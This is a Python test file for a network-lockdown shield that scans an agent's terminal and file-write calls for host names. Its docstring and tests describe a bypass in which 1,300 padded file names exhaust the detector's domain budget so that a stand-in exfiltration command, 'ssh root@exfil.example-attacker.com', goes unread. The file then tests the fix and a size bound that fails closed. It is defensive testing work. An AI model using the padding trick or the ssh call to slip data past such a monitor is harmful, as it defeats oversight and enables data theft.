"""Network Shield lockdown reads every host a call names, however many file names come before it.

Security finding (LOOP-002 cycle 74, map N18: resource exhaustion, a check skipped under padding).
Lockdown fails closed: a call naming more hosts than Blackbox reads (``MAX_HOSTS_PER_CALL``) is a
lockdown finding (``tests/plugins/test_blackbox_shields_network_lockdown_bounds.py``). But the hosts
come from ``detection/content_scanners.iter_ioc_candidates``, which keeps at most 1200 domain-shaped
words (``_IOC_BUDGETS``) and drops the rest silently; ``lockdown.read_hosts`` then discards file-shaped
names (``f1.py``) before it counts hosts. So 1200 file names use the whole domain budget without
counting as hosts or marking the call truncated, and a bare host after them
(``ssh root@exfil.example-attacker.com``) is never read: the call is allowed under lockdown.

Contract: the padded call is a lockdown finding, as the same host alone is (control). Red on
fcc7e81d31. Fake host only (a reserved-looking example name).
"""

from __future__ import annotations

import pytest

from plugins.blackbox import shields
from plugins.blackbox.shields.network import lockdown, mode as network_mode

NETWORK = shields.get("network-shield")
HOST_CALL = "ssh root@exfil.example-attacker.com"


@pytest.fixture(autouse=True)
def home(tmp_path, monkeypatch):
    monkeypatch.setenv("HOME", str(tmp_path))
    monkeypatch.setenv("BLACKBOX_HOME", str(tmp_path / "bb"))


def _mode():
    return network_mode.build(enabled=True, protections=(network_mode.LOCKDOWN,))


def test_the_host_alone_is_a_lockdown_finding():   # control
    assert [f.identifier for f in NETWORK.detect("terminal", {"command": HOST_CALL}, _mode())] == [lockdown.LOCKDOWN_ID]


def test_file_names_before_the_host_do_not_hide_it():
    padding = " ".join(f"f{n}.py" for n in range(1300))
    found = NETWORK.detect("terminal", {"command": f"cat {padding}; {HOST_CALL}"}, _mode())
    assert [f.identifier for f in found] == [lockdown.LOCKDOWN_ID], \
        "1300 file names before the host used the domain budget and the host was never read"


# -- the fix (LOOP-004): a host budget that ran out, or a text not read whole, is not a checked call --

from plugins.blackbox import detection


def test_the_candidate_reader_says_which_budget_ran_out():
    names, cut = detection.ioc_candidates(" ".join(f"f{n}.py" for n in range(1300)) + " exfil.example-attacker.com")
    assert "domain" in cut and "domain:exfil.example-attacker.com" not in " ".join(names)
    assert detection.ioc_candidates("ssh root@exfil.example-attacker.com")[1] == frozenset()


def test_a_short_call_with_no_host_still_passes_lockdown():   # control: nothing over-refused
    assert NETWORK.detect("terminal", {"command": "cat f1.py f2.py notes.md"}, _mode()) == []


# -- review: the size bound itself is part of the contract ---------------------------------------
# Under lockdown a call the scan does not read whole is refused, whatever it holds: its unread middle may
# name a host. The scan reads ``kernel.scan_windows.FULL_READ_CHARS`` (500,000 characters) in windows
# and always the text's last window, so with today's windows the first length not read whole is
# 532,001; a longer call — a plain 600 KB file write with no host at all included — is refused, the
# price of failing closed, stated here. A call up to that length is read whole, so it is judged on what it names.

from plugins.blackbox.kernel import scan_windows


def _first_length_not_read_whole() -> int:
    low, high = scan_windows.FULL_READ_CHARS, scan_windows.FULL_READ_CHARS + 4 * scan_windows.WINDOW_CHARS
    while low < high:
        middle = (low + high) // 2
        low, high = (low, middle) if scan_windows.unread_chars("x" * middle) else (middle + 1, high)
    return low


def _plain(size: int) -> dict:
    return {"path": "/tmp/notes.txt", "content": ("plain words, no host at all\n" * (size // 28 + 1))[:size]}


def test_the_scan_reads_half_a_million_characters_and_the_end():
    assert scan_windows.FULL_READ_CHARS == 500_000
    assert _first_length_not_read_whole() == 532_001


@pytest.mark.parametrize("size", ["first", 600 * 1024], ids=["the first length not read whole", "a 600 KB plain write"])
def test_a_call_the_scan_does_not_read_whole_is_refused_under_lockdown(size):
    size = _first_length_not_read_whole() if size == "first" else size
    assert [f.identifier for f in NETWORK.detect("write_file", _plain(size), _mode())] == [lockdown.LOCKDOWN_ID]


def test_a_call_read_whole_with_no_host_passes_lockdown():   # control: the bound, not the content
    """The text scanned is the call's whole argument text (its path and keys too): 1,000 characters
    leave room for them."""
    assert NETWORK.detect("write_file", _plain(_first_length_not_read_whole() - 1_000), _mode()) == []
